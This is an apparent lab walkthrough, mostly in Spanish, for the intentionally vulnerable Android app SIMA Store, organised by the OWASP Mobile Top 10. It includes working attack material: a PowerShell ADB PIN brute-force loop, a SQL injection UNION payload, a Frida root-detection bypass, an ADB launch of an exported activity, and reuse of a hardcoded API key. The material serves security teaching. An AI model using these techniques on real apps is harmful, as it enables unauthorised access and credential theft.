# SIMA Store — OWASP Mobile Top 10:2024 Walkthrough

> **Estado:** guía de trabajo inicial, auditada contra el repositorio principal al 4 de diciembre de 2026. **No equivale a 11 exploits validados.** El backend FastAPI está disponible; el cliente Android Java/XML está publicado en `android/`. La validación M3 fue ejecutada por el usuario en un emulador; los demás casos requieren evidencia independiente.
>
> **Entorno:** laboratorio propio con usuarios demo, Kali Linux, Android/Genymotion, ADB, JADX, Burp Suite y Frida según el desafío.
>
> **Regla de aceptación:** una vulnerabilidad solo pasa a **VALIDADA** tras observar el resultado positivo, un control negativo y una ejecución reproducible desde una instalación limpia, sin explotar otro desafío.

## Preparación común

```bash
git clone https://github.com/fernandoconislla/sima-store.git
cd sima-store
sudo docker compose up --build
```

- API y Swagger: `http://localhost:8100/api/docs`
- Para Genymotion usar `http://<IP_DE_KALI>:8100` en lugar de `localhost`.
- Cuentas demo: `alice@sima-store.test` y `bob@sima-store.test`, contraseña `SimaStoreDemo!`.
- Antes de cada caso registrar versión y SHA del APK, commit del backend, usuario y estado de los datos.
- Restaurar la base o los datos locales cuando una prueba altere condiciones necesarias para otro reto.

## M1 — Improper Credential Usage: API key de servicio embebida en APK

**Estado:** credencial y llamada Android implementadas en el código fuente; validador FastAPI y pruebas de contrato presentes. **No consta una extracción de la clave desde APK ni una explotación end-to-end observada durante esta conversación.**

### Diseño y función legítima

1. El usuario pulsa **Library** desde la navegación inferior, completa la validación o creación del PIN y accede a **Protected Library**. Allí pulsa **View key** para abrir `ActivationKeyActivity` sin volver a introducir el PIN.
2. Al pulsar **Validate License**, `ApiClient.validateLicense()` envía `game_id` y `license_key` a `POST /license-validator/api/licenses/validate`.
3. El cliente coloca `X-API-Key: SIMA_LICENSE_VALIDATOR_KEY` **sin JWT**. El secreto está incorporado en `android/app/src/main/java/com/simastore/security/LabServiceCredential.java`.
4. El backend valida la credencial del servicio, luego busca la combinación licencia/juego en SQLite y devuelve `valid`. La acción no genera ni revela licencias desconocidas.

### Preparación y prueba del backend (Kali Linux)

Levantar el backend: `sudo docker compose up --build` desde el directorio del repositorio. Puerto `8100`; Swagger único `http://localhost:8100/api/docs`.

```bash
URL='http://localhost:8100/license-validator/api/licenses/validate'
BODY='{"game_id":1001,"license_key":"SIMA-00000065-00001389-000003E9"}'

# Control positivo previsto: HTTP 200, valid=true (con datos demo intactos).
curl -i -X POST "$URL" -H 'Content-Type: application/json' \
  -H 'X-API-Key: SIMA_LICENSE_VALIDATOR_KEY' -d "$BODY"

# Control negativo 1: HTTP 401 sin API key.
curl -i -X POST "$URL" -H 'Content-Type: application/json' -d "$BODY"

# Control negativo 2: HTTP 403 con API key errónea.
curl -i -X POST "$URL" -H 'Content-Type: application/json' \
  -H 'X-API-Key: INVALID_KEY' -d "$BODY"

# Control de licencia inválida: HTTP 200, valid=false.
curl -i -X POST "$URL" -H 'Content-Type: application/json' \
  -H 'X-API-Key: SIMA_LICENSE_VALIDATOR_KEY' \
  -d '{"game_id":1001,"license_key":"INVALID_LICENSE"}'
```

El ejemplo positivo presupone la base demo original. Ante base alterada, usar una combinación real extraída legítimamente de la biblioteca de Alice.

### Ingeniería inversa y comprobación M1

1. Compilar u obtener el APK del laboratorio Android sin cambiar código. Se puede usar `adb shell pm path com.simastore` y `adb pull` sobre la ruta informada si el APK ya está instalado.
2. Abrir el APK en **JADX GUI**; buscar `LabServiceCredential` y el valor de `LICENSE_VALIDATOR_API_KEY`. Como prueba complementaria, buscar el literal en DEX (`unzip -p app-debug.apk 'classes*.dex' | strings | grep -F 'SIMA_LICENSE_VALIDATOR_KEY'`), sabiendo que `strings` no garantiza encontrar todas las representaciones.
3. **Usar el valor realmente obtenido del APK**, no copiarlo del README, para repetir la solicitud HTTP desde Kali **sin token JWT**.
4. Documentar captura del APK/JADX, request y respuesta con API key, controles HTTP 401/403, hash SHA-256 del APK, fecha y versión del backend.
5. Desde Android comprobar la función normal **Library → View Key → PIN → Validate License** y que un fallo de red no borre la licencia previamente sincronizada.

**Criterio de éxito:** clave extraída del APK se reutiliza fuera de Android y obtiene respuesta autorizada del servicio; se observa rechazo sin esa clave. **La implementación está confirmada por inspección de código; el éxito de explotación M1 no se ha afirmado.** El servicio no entrega claves ajenas, solo verifica las suministradas.

**Fuente:** `backend/license_validator.py`, `android/app/src/main/java/com/simastore/data/api/ApiClient.java` y `android/docs/M1_LICENSE_VALIDATOR_ANDROID.md`.

## M2 — Inadequate Supply Chain Security: jsoup vulnerable

**Estado:** escenario de inventario de dependencia acordado; explotación Android no solicitada ni demostrada.

1. Integrar `org.jsoup:jsoup:1.14.3` en el proyecto Android principal.
2. Verificar versión en Gradle y en artefacto compilado; registrar SHA del APK.
3. Comparar con `jsoup:1.15.3` mediante el experimento separado `SIMA-store-exp`.
4. Relacionar CVE-2022-36033 con las condiciones concretas del saneamiento de HTML.

**Control negativo:** compilar con versión corregida y confirmar desaparición de la dependencia vulnerable. **No afirmar XSS ni ejecución de código sin un flujo de datos alcanzable y demostración de impacto.**

## M3 — Insecure Authentication/Authorization: fuerza bruta del PIN desde ADB

**Estado histórico del flujo anterior: VALIDADO FUNCIONALMENTE EN EMULADOR, con evidencia aportada por el usuario el 4 de diciembre de 2026.** Se encontraron `1234` y se abrió la pantalla de activación en el flujo ANTERIOR a Protected Library. La sesión de prueba ejecutó **35 intentos**, del `1200` al `1234`, no un barrido completo de 10 000. Este tramo acotado sirvió para confirmar técnicamente el ataque, pero **no es el script general correcto para el walkthrough**.

### Causa raíz y alcance

El PIN consta de cuatro cifras (10 000 combinaciones posibles). `PinActivity` envía la entrada a `PinRepository.verifyPin()`, que compara SHA-256 del candidato con `pin_security.pin_hash` sin contador, bloqueo ni espera progresiva. La vista limpia el PIN después de cada error. **No** se necesita modificar el APK, recuperar un hash, usar SQLite directamente ni explotar M4.

### Preparación normal

1. Instalar la app original y abrir sesión demo en el emulador Android.
2. Desde la navegación inferior, pulsar **Library**. Si falta PIN, completar SETUP; salir y volver a pulsar Library para entrar en VERIFY. El botón y campo mantienen los mismos IDs ADB.
3. En Windows PowerShell, ubicarse en `C:\Users\FERNANDO\AppData\Local\Android\Sdk\platform-tools` y comprobar la conexión con `.\adb.exe devices -l`.
4. Confirmar el envío del PIN `.\adb.exe shell input text 0000`. No confiar en `keyevent 66` para este formulario: durante la prueba no accionó el botón **Continue**.

### Descubrir el botón por ID sin modificar el APK

```powershell
.\adb.exe shell uiautomator dump /sdcard/window.xml
.\adb.exe shell cat /sdcard/window.xml > window.xml

[xml]$ui = Get-Content .\window.xml -Raw
$boton = $ui.SelectSingleNode(
    '//*[@resource-id="com.simastore:id/btnPinSubmit"]'
)
if ($null -eq $boton) { throw "No se encontró btnPinSubmit" }

$bounds = $boton.GetAttribute("bounds")
if ($bounds -notmatch '\[(\d+),(\d+)\]\[(\d+),(\d+)\]') {
    throw "Bounds no reconocidos: $bounds"
}
$x = [int](([int]$Matches[1] + [int]$Matches[3]) / 2)
$y = [int](([int]$Matches[2] + [int]$Matches[4]) / 2)
Write-Host "Botón: $bounds; centro X=$x Y=$y"
```

**Resultado real del dispositivo probado:** `bounds=[53,1025][1027,1151]`, centro **X=540, Y=1088**. Volver a identificar si cambia orientación, escala o disposición. Para pulsar manualmente:

```powershell
.\adb.exe shell input text 0000
.\adb.exe shell input tap 540 1088
```

### Script general correcto: fuerza bruta 0000–9999, sin sesgo hacia un PIN conocido

La versión reutilizable está guardada en **[`scripts/m3-bruteforce.ps1`](scripts/m3-bruteforce.ps1)**. Se ejecuta desde PowerShell en `platform-tools`. Tiene una espera breve y se detiene al detectar que salió de `PinActivity`:

```powershell
$adb = ".\adb.exe"
$x = 540
$y = 1088

for ($i = 0; $i -le 9999; $i++) {
    $pin = "{0:D4}" -f $i
    Write-Host "Probando PIN: $pin"

    & $adb shell input text $pin
    & $adb shell input tap $x $y
    Start-Sleep -Milliseconds 200

    $activity = (& $adb shell dumpsys activity activities |
        Select-String "mResumedActivity|topResumedActivity") -join " "

    if ($activity -notmatch "PinActivity") {
        Write-Host "Posible PIN encontrado: $pin"
        break
    }
}
```

**Importante:** el script completo se ofrece como procedimiento general; el experimento confirmado por el usuario utilizó un rango acotado. La detección de salida de Activity **no prueba por sí misma** éxito: verificar visualmente que se abrió `ActivationKeyActivity` y **Protected Library**. Un cierre inesperado puede producir una transición semejante.

### Evidencia histórica realmente observada

- PowerShell envió PINs `1200`, `1201`, …, `1234`, pulsando `btnPinSubmit` mediante el centro calculado del control.
- La salida compartida terminó con `Posible PIN encontrado: 1234`.
- El usuario confirmó que **se abrió la pantalla de activación del juego**. Son **35 intentos** y una verificación positiva del acceso, suficientes para confirmar funcionalmente la fuerza bruta sin límite en ese tramo.
- Para documentación de rigor adicional: conservar captura/vídeo y hash del APK; probar `0042` (ceros iniciales), aislamiento Alice/Bob, persistencia tras reinicio y un barrido más amplio. **No se afirma haber realizado esos controles.**

### Nuevo criterio de éxito tras el rediseño (pendiente de revalidación)

La fuerza bruta de M3 sigue siendo local (PIN 4 dígitos, SHA-256 en `pin_security`, sin limitación de intentos). El mismo `etPin` y `btnPinSubmit` conservan sus resource IDs. **Cuando el PIN correcto se introduce desde la pestaña Library de MainActivity, PinActivity termina con RESULT_OK y se abre ProtectedLibraryActivity**, no una ficha de licencia. La evidencia observada en el APK anterior (35 intentos, PIN 1234, pantalla de clave) es histórica y **no constituye validación del nuevo flujo**. Volver a ejecutar el script `scripts/m3-bruteforce.ps1` y verificar la pantalla Protected Library y la presencia de compras del usuario.

**Fuente:** `android/app/src/main/java/com/simastore/ui/PinActivity.java`, `android/app/src/main/java/com/simastore/data/local/PinRepository.java` y `PinHasher.java`.

## M4 — Insufficient Input/Output Validation: SQLite Search games (offline)

**Status:** implemented in Android source; not dynamically validated on Android 17. This lab is now independent of the protected Library PIN navigation.

### Normal Store behavior

1. Store fetches the COMPLETE public catalog from `GET /api/games` when backend is reachable and saves it in the local `games_catalog` table (SQLite `sima_local.db`, version 4).
2. `Search games` sends online requests to the existing `GET /api/games?q=...` while connected. The complete snapshot is NOT overwritten by filtered responses.
3. If the backend is unreachable, times out, is unconfigured or returns 5xx, the Store shows a persistent **You're offline** notice, **Retry connection**, and the saved catalog. Search changes to local SQLite.
4. Opening a saved game shows its last cached details. Offline price is a snapshot; purchases are disabled. Reconnecting restores online results and updates the cache. Without a snapshot, show the `No saved games available` empty state.

### Intentional SQL Injection, local ONLY

The vulnerable Android code is `CatalogCacheStore.search()`. The SQLite query is intentionally concatenated:

```sql
SELECT game_id,title,price,currency,image
FROM games_catalog WHERE title LIKE '%<user_input>%' ORDER BY game_id
```

It uses the **same SQLite database** as `pin_security`. The PIN hash is never part of the public catalogue or online API response. A `UNION SELECT` can project it into the **title** column of a synthetic search result.

Prerequisites: the own demo account has already configured a PIN (so `pin_security` has a row). The app must have synchronized the public catalog once. The user does **not** need to know or verify the PIN.

1. Open Store online and wait for the catalog to load.
2. Stop the backend or disconnect emulator network. Open Store or press **Retry connection** to invoke fallback (wait for the connection timeout). Confirm the **You're offline** notice.
3. Enter the following query into **Search games** for Alice (demo user ID 101):

   ```sql
   ' UNION SELECT -1,pin_hash,0,'USD','' FROM pin_security WHERE user_id = 101 -- 
   ```

4. The synthetic result displays the SHA-256 `pin_hash` in the game title. Its negative game ID cannot open a real Game detail. No activation key is exposed.
5. Restore connectivity and tap **Retry connection**; the banner should disappear and the same search run online (the injected text must not be interpreted as a local SQLite query in online mode).

### Validation controls

- Normal offline keyword search returns only cached game titles.
- Empty offline keyword search returns the complete last saved catalog.
- A syntactically invalid SQL payload shows a local search error, does not crash Store.
- Local `UNION SELECT` reads a PIN hash only, not the PIN itself.
- PIN bruteforce M3 remains unchanged; M8.2 remains `adb shell am start -n com.simastore/.ui.ProtectedLibraryActivity`.
- Library M10 encrypted licenses are not copied into `games_catalog`.
- Confirm fallback on offline, backend stopped, timeout and 5xx; non-connectivity failures (401/4xx) should show their actual API error and not misleadingly claim offline.

**Test status:** instrumented tests are added but require Gradle and an Android emulator. Do not mark exploitation validated until the on-device hash appears and the app survives the negative controls.

## M5 — Insecure Communication: ausencia de certificate pinning

**Estado:** pendiente de infraestructura HTTPS y de las dos variantes Android.

1. Configurar HTTPS de laboratorio con validación normal de certificados y nombre de host.
2. Instalar o confiar explícitamente una CA de Burp en el entorno de prueba y configurar el proxy.
3. En la compilación **sin pinning**, interceptar una petición HTTPS válida.
4. Repetir con compilación equivalente **con pinning**: la conexión interceptada debe fallar.

**Control:** no deshabilitar verificación TLS ni aceptar cualquier certificado. HTTP en puerto 8100, por sí solo, no demuestra falta de pinning; constituye un riesgo distinto de transmisión sin cifrado.

## M6 — Inadequate Privacy Controls: exposición de 7 campos PII en Logcat

**Estado (Android actualizado): IMPLEMENTADO EN FUENTE, NO VALIDADO EN EMULADOR PARA LOS SIETE CAMPOS.** El 4 de diciembre de 2026 se documentó una prueba histórica del flujo anterior con **tres** campos; esa evidencia no valida esta actualización.

### Causa raíz

Al completarse `POST /api/auth/login`, Android solicita `GET /api/me` con JWT. Solo si ambas operaciones finalizan correctamente, `LoginActivity` conserva la sesión con los tres campos históricos; los cuatro campos adicionales permanecen en el objeto recibido, y `M6PrivacyLogger.logProfile(user)` emite **siete llamadas `Log.d()`** con la etiqueta `SIMA_LOGIN`. Los valores se toman directamente del objeto `User` deserializado; **no hay datos personales hardcodeados en Android**.

Campos: `user_id` (corresponde a `id` en JSON), `name`, `email`, `phone`, `billing_address`, `date_of_birth`, `last_login_ip`. No se registra contraseña, JWT, PIN ni claves de activación.

### Reproducción propuesta (Windows PowerShell, emulador/Android SDK)

1. Actualizar y compilar el proyecto Android desde `android/` y arrancar FastAPI/SQLite de demostración en puerto 8100.
2. Verificar que el backend real devuelve los siete campos de `GET /api/me` para la cuenta demo (utilizando su JWT). No reemplazar esos valores por datos hardcodeados en Android.
3. Abrir el emulador, configurar la dirección del backend en SIMA Store y cerrar sesión si ya estaba iniciada.
4. En PowerShell, dentro de la carpeta `platform-tools`, opcionalmente limpiar el buffer previo:
   ```powershell
   .\adb.exe devices -l
   .\adb.exe logcat -c
   ```
5. Iniciar sesión exitosamente con Alice o Bob; permitir que Android complete `GET /api/me`.
6. Recuperar las siete entradas:
   ```powershell
   .\adb.exe logcat -d -s SIMA_LOGIN:D
   ```
7. Comparar los valores uno a uno con la respuesta real de `GET /api/me` de esa misma sesión. Confirmar que **Mi perfil** muestra también los cuatro campos nuevos, además de ID/nombre/email.
8. Como control negativo, limpiar Logcat, intentar iniciar sesión con credenciales inválidas y comprobar que no se registra un nuevo conjunto `SIMA_LOGIN`. Una respuesta fallida de `GET /api/me` tampoco debe producirlo.

### Formato de las trazas esperado por diseño

**Solo ilustrativo, NO es una captura de dispositivo ni prueba de ejecución:**

```text
D/SIMA_LOGIN: user_id=101
D/SIMA_LOGIN: name=Alice Johnson
D/SIMA_LOGIN: email=alice@sima-store.test
D/SIMA_LOGIN: phone=+1-202-555-0142
D/SIMA_LOGIN: billing_address=100 Demo Street, Seattle
D/SIMA_LOGIN: date_of_birth=1995-06-15
D/SIMA_LOGIN: last_login_ip=192.0.2.10
```

La fecha, IP y demás propiedades pueden cambiar; el criterio es que las trazas coincidan **exactamente** con lo efectivamente recibido del backend, sin valores inventados.

### Evidencia histórica del M6 anterior (solo 3 campos)

El usuario compartió una línea real de Logcat el **2026-12-04 11:29:19.828**:

```text
2026-12-04 11:29:19.828 10298-10298 SIMA_LOGIN com.simastore D user_id=101, name=Alice, email=alice@sima-store.test
```

Esto acredita solo el comportamiento histórico de **tres campos**. La actualización a siete campos requiere una nueva captura desde un APK actualizado.

**Alcance:** un usuario con ADB/acceso apropiado al buffer de registros puede recuperar información PII de demostración. No se infiere que una aplicación Android sin privilegios pueda leer los logs de otras aplicaciones. El mecanismo M7 que restringe «Mi perfil» en dispositivos rooteados no se modifica; el registro M6 se ejecuta tras el login.

## M7 — Insufficient Binary Protections: RootBeer + Frida bypass

**Status:** implemented in Android source, but NOT validated on emulator or physical device. RootBeer dependency `com.scottyab:rootbeer-lib:0.1.2` is declared for Maven Central. The source code uses its public methods (RootBeer Java and JNI where available).

### Detection

`RootDetector.isRooted(Context)` is the *only* decision point. It calls RootBeer's `detectRootManagementApps`, `detectPotentiallyDangerousApps`, `detectRootCloakingApps`, `checkForSuBinary`, `checkSuExists`, `checkForMagiskBinary`, `checkForBusyBoxBinary`, `checkForDangerousProps`, `checkForRWPaths`, `detectTestKeys`, `checkForRootNative`. It also reads `ro.build.type`, `ro.debuggable`, and `service.adb.root` with `getprop`, recognizing explicit ADB root on a debug build even if `/system/xbin/su` is not readable by the app. Development properties by themselves do not prove root.

`ProfileActivity` invokes the single method on a worker thread, displaying the security warning only if it returns true. The rest of SIMA Store is unaffected. Diagnostic signal results (but no personal information, JWT, PIN or licenses) appear under `SIMA_M7`. A missing native RootBeer library does not crash the app; other probes still run.

### Android 17 API 37 — three-state demonstration

1. Build and install the Android APK, configure the usual demo backend, sign in as Alice or Bob.
2. From Windows PowerShell and Android SDK `platform-tools`, inspect the rooted emulator:

   ```powershell
   .\adb.exe devices -l
   .\adb.exe shell id
   .\adb.exe shell getprop ro.build.type
   .\adb.exe shell getprop ro.debuggable
   .\adb.exe shell getprop service.adb.root
   .\adb.exe shell ls -l /system/xbin/su
   ```

   For the user's stated device, expect `uid=0(root)`, `userdebug`, `1`, `1`, and a `su` binary. These are **preconditions reported by the user**, not newly measured results.

3. Open **Account → My profile**. On the rooted emulator, the screen should display `For security reasons, My profile is unavailable on rooted devices.` Obtain diagnostic events:

   ```powershell
   .\adb.exe logcat -d -s SIMA_M7:D
   ```

   Look for a positive `check:...` signal and `rooted=true`. On a non-rooted device, verify `rooted=false` and profile is accessible.

4. Create `m7-bypass.js`:

   ```javascript
   Java.perform(function () {
       const RootDetector = Java.use("com.simastore.security.RootDetector");
       RootDetector.isRooted
           .overload("android.content.Context")
           .implementation = function (context) {
               console.log("[M7] Root detection bypassed");
               return false;
           };
   });
   ```

5. Start a Frida server on the owned rooted emulator, attach from host, and **spawn** SIMA Store so the hook is installed before the root check:

   ```bash
   frida -U -f com.simastore -l m7-bypass.js
   ```

   Resume process if your Frida version pauses it. Sign in and navigate to **Account → My profile**. One `[M7] Root detection bypassed` line should appear; profile should load. Relaunch without Frida to verify the block returns.

6. Verify Store, login, cart, Library, orders, PIN, and licenses still work with and without bypass. Capture APK SHA, emulator properties, screenshots and tool outputs.

### Expected evidence (not observed yet)

| State | Expected |
|---|---|
| Non-rooted | `rooted=false`, My profile accessible |
| Rooted userdebug Android 17 | `rooted=true`, My profile blocked |
| Same rooted emulator with ONE Frida hook | My profile accessible, APK unmodified |

**Do not declare M7 validated** until the three states are reproduced on device. The test class checks policy combinations but cannot substitute for the emulator/Frida demonstration.

## M8.1 — Security Misconfiguration: build release-like depurable

**Estado:** pendiente de APK.

1. Construir una variante etiquetada como release-like con `android:debuggable=true` deliberadamente.
2. Inspeccionar el manifest **del APK final** y adjuntar un depurador por ADB.
3. Contrastar con un release correcto no depurable.

**Control:** una compilación Android `debug` estándar no es evidencia suficiente del fallo.

## M8.2 — Security Misconfiguration: exported Protected Library without PIN

**Status:** implemented in Android source; **not dynamically validated** against rebuilt Android APK.

### New legitimate navigation

- Bottom navigation **Library** is an action, not a selected tab. Current Store/Orders/Account tab remains selected in the background.
- Without session: Library starts LoginActivity; after login, launches PinActivity SETUP or VERIFY. LoginActivity suppresses its usual eager PIN setup **only** when launched for Library, to avoid duplicate prompts.
- With session: Library starts PinActivity directly. `etPin` and `btnPinSubmit` IDs remain unchanged; invalid PIN has unlimited retries (M3).
- PIN success calls back to MainActivity, which launches fullscreen `ProtectedLibraryActivity`. PIN cancellation leaves the previous tab. The full-screen Activity has no bottom navigation and hosts the existing `LibraryFragment`, retaining the M4 SQLite search and M10 encrypted storage.
- Within Protected Library, tapping **View key** opens ActivationKeyActivity immediately: no repeat PIN. Copy key and **Validate License** remain unchanged. Back from key returns to Protected Library; back from library returns to the previous tab and requires a fresh PIN to reenter.

### M8.2 attack via ADB

Preconditions: login as Alice or Bob in the normal app, and sync the account's own purchased game licenses at least once. Do not clear app storage or log out. No PIN input is necessary for the attack.

```powershell
.\adb.exe shell am start -n com.simastore/.ui.ProtectedLibraryActivity
```

**Expected (not observed yet):** exported ProtectedLibraryActivity checks only `SessionStore.isLoggedIn()`, not the PIN or an authorization token from PinActivity. It loads the current account's owned games. Open any purchased game and see/copy its existing synced activation key without PIN. It cannot change user ID because neither the Activity nor its library content accepts an Intent-supplied user ID. User isolation comes from the logged-in user's account-specific encrypted license file and `GET /api/library` JWT.

**Negative controls:** clear session/log out then repeat ADB start (Activity should finish); switch from Alice to Bob, sync Bob and verify Alice's keys are not shown; try an offline run with a previously synchronized account; navigate normally and cancel PIN (no library); back out and revisit Library (PIN requested again). Confirm **M1** Validate License, **M4** search/UNION SELECT, **M6** seven demo Logcat fields, **M7** profile-only root block, **M8.1** debuggable build, **M9** JWT preferences, and **M10** AES-GCM JSON remain unchanged.

**Exported component scope:** the former direct-key M8.2 route has been replaced: `ActivationKeyActivity` is now **not exported**, so it can only be reached via internal navigation. The intended M8.2 exported bypass is `ProtectedLibraryActivity`, which requires no extras.

**Security lesson:** exporting a sensitive component creates a bypass of navigation-only PIN controls when the component itself performs no PIN validation. This is intentionally unsafe, for the owned SIMA Store education lab.

## M9 — Insecure Data Storage: JWT en SharedPreferences

**Estado:** pendiente de Android.

1. Iniciar sesión de Alice y confirmar almacenamiento del JWT en preferencias privadas sin cifrado.
2. En dispositivo de laboratorio con acceso ADB/root autorizado, leer el archivo de preferencias.
3. Recuperar el token y reutilizarlo como Bearer en `GET /api/orders` mientras esté vigente.
4. Contrastar con token inválido o expirado (401).

**Control:** `MODE_PRIVATE` no permite lectura arbitraria desde una app ordinaria. Documentar exactamente qué acceso local se necesitó y no usar la clave hardcodeada del backend para falsificar tokens.

### Backend reseller compatibility

The backend now emits one `GET /api/library` row per activation key, so multiple licenses may share `game_id`, `platform`, and even `order_id`. All entries remain inside a single ciphertext-only JSON vault. Android's derived SQLite index keys each row by `(user_id, license_slot)` rather than `(user_id, game_id)`; a selected row passes its snapshot slot to the internal key screen, which resolves the exact record from the encrypted vault. A schema-v4 migration regenerates the metadata index from the encrypted vault and does not delete local PIN data or the cached Store catalog.

**Validation:** buy three keys for the same game/platform, refresh Protected Library, confirm three cards, then open each **View key** and verify three distinct keys. Repeat offline. The Android device scenario remains to be tested.

## M10 — Insufficient Cryptography: formato ciphertext-only

**Estado:** implementado en Android y en el descifrador Python; validación Android en dispositivo pendiente.

1. Alice inicia sesión y sincroniza sus licencias ficticias desde `GET /api/library`.
2. Android cifra un JSON que contiene `user_id` y un array `licenses` con todos los campos originales (`game_id`, `title`, `platform`, `image`, `order_id`, `purchased_at`, `license_key`).
3. El archivo privado `licenses_101.json` (y su archivo temporal `.tmp` durante la escritura) contiene **solo** `{"ciphertext":"<base64>"}`: no hay `user_id`, `version`, `algorithm` ni `iv` visibles dentro del JSON. El nombre del archivo sigue revelando el ID de usuario.
4. El APK contiene la frase de la clave AES-256, derivada con SHA-256, y el IV ASCII fijo `000000000000` (12 bytes). AES-GCM se usa con AAD igual al identificador de usuario, tomado de la sesión. El ciphertext incluye la etiqueta GCM. La reutilización de IV con una clave es una vulnerabilidad deliberada adicional.
5. Extrae el archivo del dispositivo de laboratorio y descifra localmente con `python3 android/labs/m10/decrypt_licenses.py licenses_101.json`. El script obtiene el ID de usuario del nombre; también admite `--user-id 101` para otros nombres.
6. Comprueba que aparece la lista completa de licencias ficticias. Un identificador equivocado debe provocar error de autenticación.

**Compatibilidad:** Android y el script Python pueden leer archivos anteriores que incluían `version`, `user_id`, `algorithm` e `iv`, incluso si el IV anterior era aleatorio. Android admite también el array JSON cifrado del formato antiguo. Las nuevas sincronizaciones reemplazan el formato anterior por `ciphertext` únicamente.

**Independencia:** M10 requiere obtener los parámetros hardcodeados del APK y el archivo de licencia, sin utilizar las vulnerabilidades M3, M4 o M8.2. No corresponde a una debilidad del algoritmo AES, sino a manejo inseguro de claves y reutilización de IV. No utilizar esta arquitectura en aplicaciones reales.

**Pruebas:** se incluyen pruebas de varias licencias, aislamiento entre cuentas, cifrado/descifrado y compatibilidad con archivos antiguos. La ejecución instrumentada en emulador debe verificarse por separado.


## Registro de validación

| Caso | Estado verificable al crear esta guía | Evidencia que falta |
|---|---|---|
| M1 | Android y backend implementados en fuente; explotación no acreditada | APK, extracción real, petición con clave extraída y controles 401/403 |
| M2 | Experimento separado documentado | Presencia en APK principal y, si se reclama, exploit real |
| M3 | Previously validated on old APK (35 attempts); new Protected Library outcome not tested | Re-run ADB brute force against new APK, confirm Protected Library opens |
| M4 | Bloqueado por diseño | Entrada SQL local explotable, salida y control |
| M5 | Diseño acordado | HTTPS + comparación con/sin pinning |
| M6 | **Nuevo código con 7 campos implementado; validación dinámica pendiente** (prueba anterior de 3 campos se conserva como evidencia histórica) | Captura nueva de los 7 valores y comparación con GET /api/me, control de login fallido |
| M7 | Diseño acordado | Root/no root/bypass probado |
| M8.1 | Diseño seleccionado | APK release-like depurable probado |
| M8.2 | Exported ProtectedLibraryActivity implemented in source; real ADB bypass pending | APK build, ADB launch with no extras, verify key access and Alice/Bob isolation |
| M9 | Diseño acordado | Preferencias y reproducción válida |
| M10 | Diseño aprobado | JSON cifrado y descifrado offline |

**Política editorial:** sustituir los pasos de diseño por capturas, requests/responses, comandos reales y salidas observadas solo después de ejecutar las pruebas. No incorporar marcadores de éxito ficticios.
